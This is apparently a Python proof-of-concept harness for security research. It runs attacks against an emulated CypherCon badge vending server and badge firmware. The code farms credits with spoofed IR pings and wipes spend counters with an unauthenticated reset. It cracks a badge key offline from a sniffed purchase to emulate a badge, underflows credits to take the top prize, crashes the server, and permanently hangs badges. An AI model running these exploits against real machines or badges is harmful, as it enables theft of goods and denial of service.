#!/usr/bin/env python3
"""Attack proofs against the real Vendo_server.pl, run in emulation.

    python3 harness/attacks.py            # run everything
    python3 harness/attacks.py E3 E4      # run some
    python3 harness/attacks.py E3 --blind [--gpu]   # key recovery over the whole 2^32 seed space

Each proof prints what it observed and the process exits non-zero if any claimed effect
did not happen. "Vended" always means the emulated controller board received a dispense
command from the server, not that a log line was printed.
"""
import os
import re
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

from sim import Sim, load_keys, UPSTREAM, FLAGGED  # noqa: E402
from attacker import EmulatedBadge, crack, farm_frames, sniff_transaction  # noqa: E402
from proto import frame  # noqa: E402
from proto.badge import Badge, BadgeHung, MODE_ACTIVE, MODE_SLEEP  # noqa: E402
from proto.dump import (FLAG_CON_START, FLAG_DEAD, FLAG_QUEST_DONE, FLAG_QUEST_START, FLAG_UBER)  # noqa: E402

KEYS = load_keys()
ME = 0x01B5                    # "our" badge for the demos (437); its key is only used to build the honest badge
ME_SEED, ME_INDEX = 4245513479, 9

# code -> (item, cost, row, col) for the items used below (Vendo_server.pl:36-80)
ITEM = {"42": (3, 25, 0, 0), "998001": (1, 37, 1, 4), "8675309": (11, 50, 3, 0),
        "47688283": (30, 75, 4, 8), "1337": (33, 65536, 1, 1), "5663": (7, 1, 4, 3)}


class Fail(Exception):
    pass


def check(cond, msg):
    if not cond:
        raise Fail(msg)
    print("    ok: " + msg)


def honest_badge(n_seen=5):
    b = Badge(ME, KEYS[ME], con_started=True, mode=MODE_ACTIVE)
    for i in range(1, n_seen):
        b.on_ir(frame.Frame(1, 0, i).encode())
    return b


GATE = '$vend_costs[$vend_inputs{$keypad_buffer}] <= $badge_info{"credits"} && '
LIVE_COSTS = "my @vend_costs = (-6, 37, 37, 25, 37, 10, 37,  1,  1,  1, 10,  50,  50, 10,  50,  1, 37, 15,  1,  1, 37, 37,  1, 25, 10, 37,  50, 10,  1, 10,  75, 25, 25, 65536, -1, -2, -3, -4, -5);"


CREDITS_LINE = '${$badge_info}{"credits"} = ${$badge_info}{"interaction_cnt"} - hex(${$badge_info}{"spent"});'


POST_OLD = '$temp = $badge_info{"credits"};'
POST_COND = '($temp - $vend_costs[$vend_inputs{$keypad_buffer}])  == $badge_info{"credits"}'


def server_variant(gate=True, red_cost=65536, wrap16=False, postcheck="credits"):
    """A generated copy of Vendo_server.pl differing from upstream in at most four places:

    gate=False     removes the one clause the design workbook says should not exist. 'crypto and credits':
                   "do NOT verify the badge has enough credits using this number (use for display only) instead
                   use the update credit handshake to validate credits."  (shipped line 429)
    red_cost=N     changes item 33's price in the live cost table (shipped line 78) from 65536 to N.
    wrap16=True    makes the server's credits a 16-bit unsigned value (shipped line 935), which is what the
                   workbook's "max credits if the handshake is broken = 65536 (0xFFFF)" assumes. Perl as shipped
                   lets it go negative instead.
    postcheck      what the server requires of the rescan before it vends (shipped line 573):
                   "credits"  as shipped: old credits - table price == new credits
                   "spent"    the workbook's wording (crypto and credits, step 9): "Verify the 'spent credits'
                              counter went up by the requested amount", i.e. by the two bytes that were sent
                   "none"     the designer's IR test tool (Cyphercon_2020_test.pl:532-548): a valid type-4
                              reply alone is "Packet all good. Vend the LOOT!!"
    """
    path = os.path.join(UPSTREAM, "Vendo_server.pl")
    if gate and red_cost == 65536 and not wrap16 and postcheck == "credits":
        return path
    src = open(path, encoding="latin-1").read()
    assert src.count(GATE) == 1 and src.count(LIVE_COSTS) == 1 and src.count(CREDITS_LINE) == 1
    assert src.count(POST_OLD) == 1 and src.count(POST_COND) == 1
    if not gate:
        src = src.replace(GATE, "")
    if red_cost != 65536:
        src = src.replace(LIVE_COSTS, LIVE_COSTS.replace("65536", str(red_cost)))
    if wrap16:
        src = src.replace(CREDITS_LINE, CREDITS_LINE[:-1].replace(' = ', ' = (') + ") & 0xFFFF;")
    if postcheck == "none":
        src = src.replace(POST_COND, "1")
    elif postcheck == "spent":
        src = src.replace(POST_OLD, POST_OLD + ' my $old_spent = hex($badge_info{"spent"});')
        src = src.replace(POST_COND, '(hex($badge_info{"spent"}) - $old_spent) == ((ord($creditH) << 8) | ord($creditL))')
    else:
        assert postcheck == "credits"
    out = os.path.join(ROOT, "build", "Vendo_server_%s_red%d%s%s.pl" % (
        "gate" if gate else "nogate", red_cost, "_wrap16" if wrap16 else "", "" if postcheck == "credits" else "_post" + postcheck))
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, "w", encoding="latin-1") as fh:
        fh.write(src)
    return out


def variant_flags(gate=True, red_cost=65536, wrap16=False, postcheck="credits"):
    """The four knobs of server_variant() as command-line flags of the flagged server
    (cyphercon_ir/vendo_server_flags/Vendo_server_flags.pl). The defaults give no flags: the published server."""
    assert postcheck in ("credits", "spent", "none")
    flags = []
    if not gate:
        flags.append("--no-credit-gate")
    if red_cost != 65536:
        flags.append("--red-price=%d" % red_cost)
    if wrap16:
        flags.append("--unsigned")
    if postcheck != "credits":
        flags.append("--postcheck=" + postcheck)
    return flags


def flagged_server(gate=True, red_cost=65536, wrap16=False, postcheck="credits", extra=()):
    """The same variant as server_variant(), but as (path, [flags]) of the one flagged server, for Sim(server=...).
    Nothing is generated. extra: further flags, for example ["--fix-missing-key"]."""
    return (FLAGGED, variant_flags(gate, red_cost, wrap16, postcheck) + list(extra))


def design_intent_server():
    return server_variant(gate=False)


def stock_badge_with_inflated_count(target=4096):
    """A real badge (firmware model), no key knowledge used: reset + con-start + button + farm, repeated
    WITHOUT a power cycle. The reset clears the bitmap but not the firmware's RAM count (asm 776-796), so the
    count the badge checks spends against grows by 767 per cycle while its dump still shows at most 767 ids."""
    b = honest_badge(2)
    frames = farm_frames()
    for raw in frames:
        b.on_ir(raw)
    cycles = 0
    while b.count < target:
        b.on_ir(frame.reset_frame())
        b.on_ir(frames[0])
        b.wake()
        for raw in frames:
            b.on_ir(raw)
        cycles += 1
    return b, cycles


# ---------------------------------------------------------------------------------------------
def E0_baseline():
    """Honest badge, honest purchase. Establishes that the harness runs the real flow."""
    b = honest_badge(40)
    with Sim() as s:
        check(s.insert_and_wait(b), "server scanned the badge")
        cr0 = s.badge_row(ME)[0]
        r = s.buy("42")
        check(r["outcome"] == "vended" and r["dispensed"] == ITEM["42"][2:], "item 3 dispensed at row 0 col 0")
        check(s.spending_rows()[-1] == ("%04X" % ME, 3, 25), "spending row written")
        check(b.spent == 25, "badge's own spent counter is 25")
        r = s.buy("8675309")
        check(r["outcome"] == "insufficient" and r["dispensed"] is None,
              "50-credit item refused with %d credits left" % (cr0 - 25))


def E1_spoofed_pings():
    """768 credits with no crypto: any frame with a new sender id earns a bit (asm 1327-1434)."""
    b = honest_badge(2)
    before = b.available()
    for raw in farm_frames():
        b.on_ir(raw)
    check(b.count == 768 and b.available() == 768, "real badge went from %d to 768 credits on 767 spoofed pings" % before)
    asleep = honest_badge(2)
    asleep.sleep()
    for raw in farm_frames():
        asleep.on_ir(raw)
    check(asleep.count == 2, "a sleeping badge ignores them: the owner must have pressed the button in the last 15 minutes")
    with Sim() as s:
        check(s.insert_and_wait(b), "server scanned the farmed badge")
        check(s.badge_row(ME)[:2] == (768, 768), "server computes 768 credits")
        got = []
        for code in ("47688283", "8675309", "998001", "42"):
            if code == "47688283":
                continue            # quest item, see E6
            r = s.buy(code)
            got.append(r["dispensed"])
            time.sleep(0.3)
        check(all(got), "bought items worth 50+37+25 with farmed credits: %s" % got)
        r = s.buy("1337")
        check(r["outcome"] == "insufficient", "Red Badge (65536) still refused at 768 - spent")


def E2_reset_and_refarm():
    """The unauthenticated 0xDE packet wipes 'spent'. Reset, start con, farm again: unlimited money."""
    b = honest_badge(2)
    for raw in farm_frames():
        b.on_ir(raw)
    with Sim() as s:
        s.insert_and_wait(b)
        total = 0
        for rnd in range(3):
            n = 0
            while True:
                r = s.buy("8675309")          # 50 credits each
                if r["outcome"] != "vended":
                    break
                n += 1
                time.sleep(0.2)
            total += n
            print("    round %d: bought %d x 50-credit items, badge spent=%d count=%d" % (rnd, n, b.spent, b.count))
            check(n == 15, "15 purchases per 768 credits")
            s.remove()
            time.sleep(0.5)
            b.on_ir(frame.reset_frame())
            check(b.spent == 0 and not b.seen, "reset packet cleared spent and the bitmap")
            frames = farm_frames()
            b.on_ir(frames[0])               # carries the con-start status bit: restarts the game, logs one id...
            b.on_ir(frames[1])
            check(len(b.seen) == 1, "...and then the badge is asleep again: only one id was logged")
            b.wake()                         # the attacker presses the button on their own badge (awake for 15 min)
            for raw in frames:
                b.on_ir(raw)
            s.insert_and_wait(b)
        check(total == 45, "45 items across three reset cycles on one badge")
        check(b.count > 768, "firmware's internal count is now %d (never cleared by reset; bitmap holds 767)" % b.count)


def E3_sniff_crack_emulate(blind=False, gpu=False):
    """Sniff one purchase by our own badge, recover its key offline, then vend with no badge at all."""
    b = honest_badge(30)
    with Sim() as s:
        s.insert_and_wait(b)
        r = s.buy("5663")                     # a 1-credit item is enough
        check(r["outcome"] == "vended", "honest 1-credit purchase captured")
        tx = sniff_transaction(s.ir_log)
        s.remove()
        print("    sniffed: badge 0x%04x once %04x  type3 %s  type4 %s" %
              (tx["badge_id"], tx["once"], tx["type3"][10:20].hex(), tx["type4"][10:20].hex()))
        t0 = time.time()
        if blind:
            key, seed, idx, out = crack(tx, gpu=gpu)
        else:
            # same search, restricted to a window that contains the answer so the suite stays fast;
            # run with --blind for the full 2^32 sweep
            key, seed, idx, out = crack(tx, start=ME_SEED - (1 << 22), end=min(ME_SEED + (1 << 22), 0xFFFFFFFF), gpu=gpu)
        dt = time.time() - t0
        check(key is not None, "cracker returned a key in %.1fs (%s search, %s)" % (dt, "blind full-space" if blind else "windowed", "GPU" if gpu else "CPU"))
        check(key == KEYS[ME], "recovered key %s equals the key-file entry" % key.hex())
        check((seed, idx) == (ME_SEED, ME_INDEX), "seed %d, session index %d" % (seed, idx))

        time.sleep(0.5)
        fake = EmulatedBadge(ME, key, cnt=768, spent=0)
        check(s.insert_and_wait(fake), "server accepted the emulated badge's dump")
        n = 0
        for _ in range(4):
            r = s.buy("8675309")
            n += r["outcome"] == "vended"
            time.sleep(0.2)
            fake.spent = 0                    # the dump is ours to write: just say nothing was spent
            s.remove(); time.sleep(0.4); s.insert_and_wait(fake)
        check(n == 4, "4 of 4 purchases vended to a device that is not a badge")
    return dt


def E4_red_badge():
    """Item 33 (code 1337, 65536 credits)."""
    key = KEYS[ME]
    print("  (a) shipped server, attacker holds the key and controls the whole dump")
    with Sim() as s:
        fake = EmulatedBadge(ME, key, cnt=768, spent=0)
        s.insert_and_wait(fake)
        check(s.badge_row(ME)[0] == 768, "768 is the most the dump format can express (96 bytes of bitmap, spent >= 0)")
        r = s.buy("1337")
        check(r["outcome"] == "insufficient" and r["dispensed"] is None, "refused at Vendo_server.pl:429")
        check(not fake.requests, "no type-3 request was ever sent, so the handshake is never reached")

    print("  (b) design-intent server (gate removed), real badge firmware with farmed credits")
    srv = design_intent_server()
    with Sim(server=srv) as s:
        b = honest_badge(2)
        for raw in farm_frames():
            b.on_ir(raw)
        s.insert_and_wait(b)
        r = s.buy("1337")
        t3 = [raw for d, raw in s.ir_log if raw[7] == frame.T_SPEND]
        check(len(t3) == 1, "server sent a type-3 request")
        from proto import speck
        p = speck.decrypt(key, t3[0][10:20])
        check(p[4:6] == b"\x10\x00", "requested credits field is 0x1000 = 4096, not 65536 (sprintf %04X -> '10000')")
        check(r["dispensed"] is None and b.spent == 0, "this badge has count - spent = %d < 4096, so the firmware stays silent: no vend" % b.available())
        s.remove(); s.insert_and_wait(b)
        check(s.buy("8675309")["dispensed"] == (3, 0), "control: the same badge on the same server does buy a 50-credit item")

    print("  (c) design-intent server, emulated badge with the key")
    with Sim(server=srv) as s:
        fake = EmulatedBadge(ME, key, cnt=768, spent=0)

        def underflow(self, want):
            # server will demand new_credits == old_credits - 65536 = 768 - 65536 = -64768
            self.cnt, self.spent = 767, 0xFFFF
        fake.after_spend = underflow
        s.insert_and_wait(fake)
        r = s.buy("1337")
        check(r["outcome"] == "vended" and r["dispensed"] == (1, 1), "Red Badge dispensed from row 1 col 1")
        check(s.spending_rows()[-1] == ("%04X" % ME, 33, 65536), "spending row: item 33, cost 65536")
        check(s.badge_row(ME)[0] == -64768, "server recorded credits = -64768")


def E5_missing_key_crash():
    """A dump that claims an id with no key file entry kills the server process."""
    missing = [i for i in range(0x300) if i not in KEYS]
    victim = missing[0]
    print("    ids without a key: %d of 768, using 0x%04x" % (len(missing), victim))
    with Sim() as s:
        fake = EmulatedBadge(victim, key=None, cnt=768)
        check(s.insert_and_wait(fake), "server scanned the key-less id")
        r = s.buy("5663")
        time.sleep(0.5)
        check(not s.alive(), "server process exited")
        m = re.search(r"Can't use .* as an ARRAY ref[^\n]*", s.log)
        check(m is not None, "perl died: %s" % (m.group(0) if m else s.log[-200:]))
        check(r["dispensed"] is None, "nothing dispensed")


def E6_free_quest_item():
    """Item 30 (Necrollamacon, 75) is gated on a dump flag. Two ways to get the flag for free."""
    print("  (a) real badge firmware, spoofed quest packets only")
    b = honest_badge(2)
    for raw in farm_frames():
        b.on_ir(raw)
    V = frame.VENDO_ID
    tid = bytes([ME >> 8, ME & 0xFF])
    b.on_ir(frame.Frame(0, frame.T_QUEST_START, V, tid).encode())
    check(b.flags & FLAG_QUEST_START, "spoofed type 6 from id 0x02FF set quest-start")
    b.kill()                                             # stand-in for starving the badge (or use type 7, see writeup)
    b.on_ir(frame.Frame(1, frame.T_PING, 0x0240).encode())   # "founder" ping: records quest id and resurrects
    check(not b.flags & FLAG_DEAD and b.quest_id == 0x0240, "spoofed founder ping resurrected it and set quest id")
    b.on_ir(frame.Frame(0, frame.T_QUEST_DONE, V, tid).encode())
    check(b.flags & FLAG_QUEST_DONE, "spoofed type 0x0B set quest-done")
    with Sim() as s:
        s.insert_and_wait(b)
        r = s.buy("47688283")
        check(r["outcome"] == "vended" and r["dispensed"] == (4, 8), "Necrollamacon dispensed")

    print("  (b) honest badge without the flag is refused")
    with Sim() as s:
        b2 = honest_badge(2)
        for raw in farm_frames():
            b2.on_ir(raw)
        check(s.insert_and_wait(b2) and s.badge_row(ME)[0] >= 75, "control badge scanned with enough credits for the item")
        s.press("47688283Z")
        time.sleep(2.5)
        check(not s.ctrl.dispensed and b2.spent == 0, "no vend, no handshake")
        check(s.buy("8675309")["dispensed"] == (3, 0), "and the same badge then buys an ungated item, so the refusal was the quest flag")


def E7_uber_hang():
    """Two unauthenticated type-0x0A packets lock a badge up until its battery is pulled (asm 1068-1094)."""
    b = honest_badge(5)
    pkt = frame.Frame(0, frame.T_UBER, frame.VENDO_ID, bytes([ME >> 8, ME & 0xFF])).encode()
    b.on_ir(pkt)
    check(b.flags & FLAG_UBER, "first packet sets uber (itself a free 'prize' state)")
    try:
        b.on_ir(pkt)
        hung = False
    except BadgeHung:
        hung = True
    check(hung, "second packet: ISR loops forever (model raises BadgeHung)")
    check(b.on_ir(frame.Frame(0, frame.T_DUMP_REQ, frame.VENDO_ID).encode()) == [], "hung badge no longer answers a dump request")
    b.power_cycle(); b.wake()
    check(b.flags & FLAG_UBER, "uber flag survives the power cycle, so the next type-0x0A hangs it again")
    b.on_ir(frame.reset_frame())
    check(not b.flags & FLAG_UBER, "only the factory-reset packet clears it (and everything else)")


def E8_id_low_byte_0A():
    """Not an attack: a server bug. A badge whose id ends in 0x0A pays and gets nothing (Vendo_server.pl:528)."""
    bid = 0x000A
    b = Badge(bid, KEYS[bid], con_started=True, mode=MODE_ACTIVE)
    for i in range(0x20, 0x60):
        b.on_ir(frame.Frame(1, 0, i).encode())
    with Sim() as s:
        check(s.insert_and_wait(b), "badge 0x000A scanned")
        before = b.spent
        r = s.buy("42")
        check(r["dispensed"] is None and r["outcome"] == "crypto_error", "server reports a crypto error and does not vend")
        check(b.spent == before + 25, "but the badge accepted the request and debited 25 credits")
        check("Packet ERROR checksum wrong" in r["log"], "the type-4 header was not stripped ('.' does not match 0x0A), so decrypt ran on the wrong bytes")
    b2 = Badge(0x000B, KEYS[0x000B], con_started=True, mode=MODE_ACTIVE)
    for i in range(0x20, 0x60):
        b2.on_ir(frame.Frame(1, 0, i).encode())
    with Sim() as s:
        s.insert_and_wait(b2)
        check(s.buy("42")["outcome"] == "vended", "control: neighbouring id 0x000B buys the same item normally")


def E9_charge_one_id_log_another():
    """The verify rescan is not tied to the id that was charged: the vend is logged against whatever id answers."""
    fake = EmulatedBadge(ME, KEYS[ME], cnt=100, spent=0)
    framed = 0x0123

    def swap(self):
        self.id = framed            # answer the verify rescan (and everything after) as someone else
    fake.after_reply = swap
    with Sim() as s:
        s.insert_and_wait(fake)
        r = s.buy("42")
        check(r["outcome"] == "vended", "item vended")
        check(s.spending_rows()[-1] == ("%04X" % framed, 3, 25), "spending row names 0x%04X, which never took part in the handshake" % framed)


def self_debit(badge, key, credits):
    """Act as a vending machine toward our OWN real badge (we know its key): push its spent counter up."""
    from proto.dump import Dump, spend_request_plain
    from proto import speck
    d = Dump.decode(frame.decode(badge.on_ir(frame.Frame(0, frame.T_DUMP_REQ, frame.VENDO_ID).encode())[0]).data)
    plain = spend_request_plain(badge.id, d.once, credits, b"\x11\x22\x33")
    return bool(badge.on_ir(frame.Frame(0, frame.T_SPEND, frame.VENDO_ID, speck.encrypt(key, plain)).encode()))


def E10_red_badge_matrix():
    """Red Badge on the published server and the seven variants that keep its rescan rule, for four kinds of attacker."""
    import red_matrix
    rows = red_matrix.main(["--quick"])
    R = {(r["price"], r["gate"], r["unsigned"]): r["results"] for r in rows}
    check(not any(R[(65536, True, False)].values()), "as published (65536, gate, signed): nobody wins")
    check(not any(R[(4096, True, False)].values()), "price 4096 alone: nobody wins")
    check(R[(65536, False, False)]["evil"] and R[(65536, False, False)]["relay"] and not R[(65536, False, False)]["stock"],
          "gate removed, 65536: the evil badge wins, and so does a keyless relay in front of an inflated stock badge")
    check(R[(4096, False, False)]["stock"], "gate removed, 4096: a stock badge alone, no key, no socket device")
    check(all(R[(4096, True, True)].values()),
          "16-bit credits, gate kept, 4096: everyone wins, the stock badge by being reset while it sits in the socket")
    check(not any(R[(65536, True, True)].values()) and not any(R[(65536, False, True)].values()),
          "16-bit credits at 65536: nobody, the price is one more than the balance can reach")


def E11_evil_badge():
    """One evil badge, not told which server it faces: ordinary items on every variant."""
    from proto.evil import EvilBadge
    key = KEYS[ME]
    for wrap16 in (False, True):
        for gate in (True, False):
            with Sim(server=server_variant(gate=gate, wrap16=wrap16)) as s:
                evil = EvilBadge(ME, key)
                if not s.insert_and_wait(evil):
                    raise Fail("evil badge was not scanned")
                r = s.buy("8675309")
                check(r["outcome"] == "vended" and r["dispensed"] == (3, 0),
                      "ordinary 50-credit item from the evil badge (gate %s, %s credits)" % ("present" if gate else "removed", "16-bit" if wrap16 else "signed"))


ALL = [E0_baseline, E1_spoofed_pings, E2_reset_and_refarm, E3_sniff_crack_emulate, E4_red_badge,
       E5_missing_key_crash, E6_free_quest_item, E7_uber_hang, E8_id_low_byte_0A, E9_charge_one_id_log_another, E10_red_badge_matrix, E11_evil_badge]


def main(argv):
    blind = "--blind" in argv
    gpu = "--gpu" in argv
    want = [a for a in argv if not a.startswith("-")]
    failed = []
    for fn in ALL:
        tag = fn.__name__.split("_")[0]
        if want and tag not in want:
            continue
        print("\n== %s: %s" % (fn.__name__, (fn.__doc__ or "").strip().splitlines()[0]))
        try:
            if fn is E3_sniff_crack_emulate:
                fn(blind=blind, gpu=gpu)
            else:
                fn()
            print("   PASS")
        except Fail as e:
            print("   FAIL: %s" % e)
            failed.append(tag)
    print("\n%d failed%s" % (len(failed), (": " + " ".join(failed)) if failed else ""))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
